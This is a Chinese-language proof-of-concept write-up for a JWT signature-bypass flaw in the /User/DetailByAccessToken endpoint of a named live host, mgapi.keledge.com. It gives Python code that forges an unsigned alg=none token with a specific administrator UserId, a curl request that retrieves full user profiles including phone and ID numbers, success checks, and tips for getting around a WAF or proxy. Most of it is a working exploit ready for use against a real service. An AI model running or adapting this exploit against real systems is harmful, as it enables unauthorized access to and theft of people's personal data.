# mgapi.keledge.com /User/DetailByAccessToken JWT 签名不校验 → 读取任意用户档案

## 前置条件
- 目标 https://mgapi.keledge.com 可达（必要时 --resolve 并显式禁本地代理）。
- 无需任何账号 / 登录态 / Cookie / 有效签名。
- 已知或可枚举任意 UserId（管理员示例 UserId=1082867005834395648）。

## 原理
/User/DetailByAccessToken 按请求参数 X_Public_AccessToken 里的 JWT 直接解析 user claim 取 UserId，再返回该用户完整档案，但**不校验 JWT 签名**。因此 header 用 alg=none、payload 塞目标 UserId、签名段留空即可读到任意用户数据。
对照组证明：/User/Permission、/Log/AdminLogList 会校验签名，同一伪造 token 返回 Code 34「用户还未登录」；垃圾 token 访问 DetailByAccessToken 返回 Code 21 NullReference（会尝试解析 user claim 但失败），坐实本端点确实按 JWT user claim 取 UserId 且跳过验签。

## 复现

### 1) 生成 alg=none 无签名 JWT（签名段留空）
```python
import base64, json
b64 = lambda d: base64.urlsafe_b64encode(json.dumps(d, separators=(',',':')).encode()).decode().rstrip('=')
header  = b64({"alg":"none","typ":"JWT"})
payload = b64({"user":{"UserId":1082867005834395648,"IsAdmin":True,"ClientIp":"x"}})
token = f"{header}.{payload}."   # 结尾点号后无签名
print(token)
```

### 2) 请求
```bash
curl -sk 'https://mgapi.keledge.com/User/DetailByAccessToken?X_Public_AccessToken=<上述token>'
```

### 3) 判据
- 正向命中：HTTP 200，body 含 `"Success":true,"Code":200`，`Data` 返回目标用户完整档案；命中管理员时含 `"UserType":1,"NickName":"admin_api"` 以及 MobilePhone / IdenttyNumber 等 PII。
- 阴性对照（验签端点）：同一 token 访问 `/User/Permission` 或 `/Log/AdminLogList` → `{"Success":false,"Code":34,"Description":"用户还未登录"}`。
- 结构对照：垃圾 token 访问 DetailByAccessToken → `Code 21 NullReference`（解析 user claim 失败）。

## 常见失败原因
1. 目标在某前置 WAF/代理后 → 需直连并显式禁本地代理（`--resolve` / `curl --noproxy '*'`）。
2. header 必须显式 `alg=none`，签名段留空；若被要求必须带签名段，可试 header 同时带 alg=none 并保持空签名。
3. `user.UserId` 必须是真实存在的用户 id，否则返回空 Data 或业务错误。